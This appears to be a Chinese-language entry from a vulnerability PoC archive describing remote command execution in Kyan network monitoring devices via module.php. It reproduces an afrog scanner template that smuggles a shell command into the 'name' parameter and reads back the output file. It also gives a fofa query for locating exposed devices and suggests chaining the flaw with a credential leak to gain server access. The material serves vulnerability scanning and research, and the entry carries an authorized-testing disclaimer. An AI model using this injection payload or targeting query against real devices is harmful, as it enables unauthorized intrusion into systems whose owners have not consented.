---
title: 'kyan-network-module-php-rce: Kyan 网络监控设备 module.php 远程命令执行漏洞'
cve: ''
severity: 高危
type: ''
vendor: ''
product: kyan network module php
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/zan8in/afrog/blob/main/pocs/afrog-pocs/vulnerability/kyan-network-module-php-rce.yaml
biupoc_url: https://poc.biu.life/ti/DKED0rcpuY0Fts7sWZFccNtXY5gohunVAZlp-LDfp5WUKwQ04nMDyaqcmDZCV9QQti2n4fzaJUhZdcQrlSNlvNPqWDoNcQp1SrueZO65pXWCekJPhKU8VYM5OTG03VuZrZDoHz_EnTpUeH9I_zA
references:
- https://www.saury.net/1617.html
- https://github.com/Threekiii/Vulnerability-Wiki/blob/master/docs-base/docs/iot/Kyan-%E7%BD%91%E7%BB%9C%E7%9B%91%E6%8E%A7%E8%AE%BE%E5%A4%87-run.php-%E8%BF%9C%E7%A8%8B%E5%91%BD%E4%BB%A4%E6%89%A7%E8%A1%8C%E6%BC%8F%E6%B4%9E.md
- https://github.com/Threekiii/Vulnerability-Wiki/blob/master/docs-base/docs/iot/Kyan-%E7%BD%91%E7%BB%9C%E7%9B%91%E6%8E%A7%E8%AE%BE%E5%A4%87-time.php-%E8%BF%9C%E7%A8%8B%E5%91%BD%E4%BB%A4%E6%89%A7%E8%A1%8C%E6%BC%8F%E6%B4%9E.md
- https://it.idocdown.com/app/articles/blogs/detail/5042
- https://blog.csdn.net/2401_84281720/article/details/138979532
- https://www.ddosi.org/afrog/
- https://vuls.vercel.app/PeiQi/wiki/iot/rConfig/rConfig%20ajaxArchiveFiles.php%20%E5%90%8E%E5%8F%B0%E8%BF%9C%E7%A8%8B%E5%91%BD%E4%BB%A4%E6%89%A7%E8%A1%8C%E6%BC%8F%E6%B4%9E/
---

# kyan-network-module-php-rce: Kyan 网络监控设备 module.php 远程命令执行漏洞

> 数据来源：[BiuPoC](https://poc.biu.life/ti/DKED0rcpuY0Fts7sWZFccNtXY5gohunVAZlp-LDfp5WUKwQ04nMDyaqcmDZCV9QQti2n4fzaJUhZdcQrlSNlvNPqWDoNcQp1SrueZO65pXWCekJPhKU8VYM5OTG03VuZrZDoHz_EnTpUeH9I_zA) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：kyan network module php
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

Kyan 网络监控设备 module.php 可在身份验证的情况下执行任意命令, 配合账号密码泄露漏洞，可以获取服务器权限，存在远程命令执行漏洞fofa: title="platform - Login"

## PoC

```yaml
id: kyan-network-module-php-rce

info:
  name: Kyan 网络监控设备 module.php 远程命令执行漏洞
  author: zan8in
  severity: critical
  verified: false
  description: |-
    Kyan 网络监控设备 module.php 可在身份验证的情况下执行任意命令, 配合账号密码泄露漏洞，可以获取服务器权限，存在远程命令执行漏洞
    fofa: title="platform - Login"
  tags: kyan,rce
  created: 2023/09/03

set:
  randstr: randomLowercase(12)
rules:
  r0:
    request:
      method: GET
      path: /module.php?cmd=delete&name=;id>{{randstr}}.txt;
    expression: response.status == 200
  r1:
    request:
      method: GET
      path: /{{randstr}}.txt
    expression: response.status == 200 && "((u|g)id|groups)=[0-9]{1,4}\\([a-z0-9]+\\)".bmatches(response.body)
expression: r0() && r1()
```

独立文件：[`pocs/2025/2025_kyan-network-module-php-rce-kyan-网络监控设备-module-php-远程命令执行漏洞.yaml`](../../pocs/2025/2025_kyan-network-module-php-rce-kyan-网络监控设备-module-php-远程命令执行漏洞.yaml)


## 参考链接

- 来源：https://github.com/zan8in/afrog/blob/main/pocs/afrog-pocs/vulnerability/kyan-network-module-php-rce.yaml
- https://www.saury.net/1617.html
- https://github.com/Threekiii/Vulnerability-Wiki/blob/master/docs-base/docs/iot/Kyan-%E7%BD%91%E7%BB%9C%E7%9B%91%E6%8E%A7%E8%AE%BE%E5%A4%87-run.php-%E8%BF%9C%E7%A8%8B%E5%91%BD%E4%BB%A4%E6%89%A7%E8%A1%8C%E6%BC%8F%E6%B4%9E.md
- https://github.com/Threekiii/Vulnerability-Wiki/blob/master/docs-base/docs/iot/Kyan-%E7%BD%91%E7%BB%9C%E7%9B%91%E6%8E%A7%E8%AE%BE%E5%A4%87-time.php-%E8%BF%9C%E7%A8%8B%E5%91%BD%E4%BB%A4%E6%89%A7%E8%A1%8C%E6%BC%8F%E6%B4%9E.md
- https://it.idocdown.com/app/articles/blogs/detail/5042
- https://blog.csdn.net/2401_84281720/article/details/138979532
- https://www.ddosi.org/afrog/
- https://vuls.vercel.app/PeiQi/wiki/iot/rConfig/rConfig%20ajaxArchiveFiles.php%20%E5%90%8E%E5%8F%B0%E8%BF%9C%E7%A8%8B%E5%91%BD%E4%BB%A4%E6%89%A7%E8%A1%8C%E6%BC%8F%E6%B4%9E/
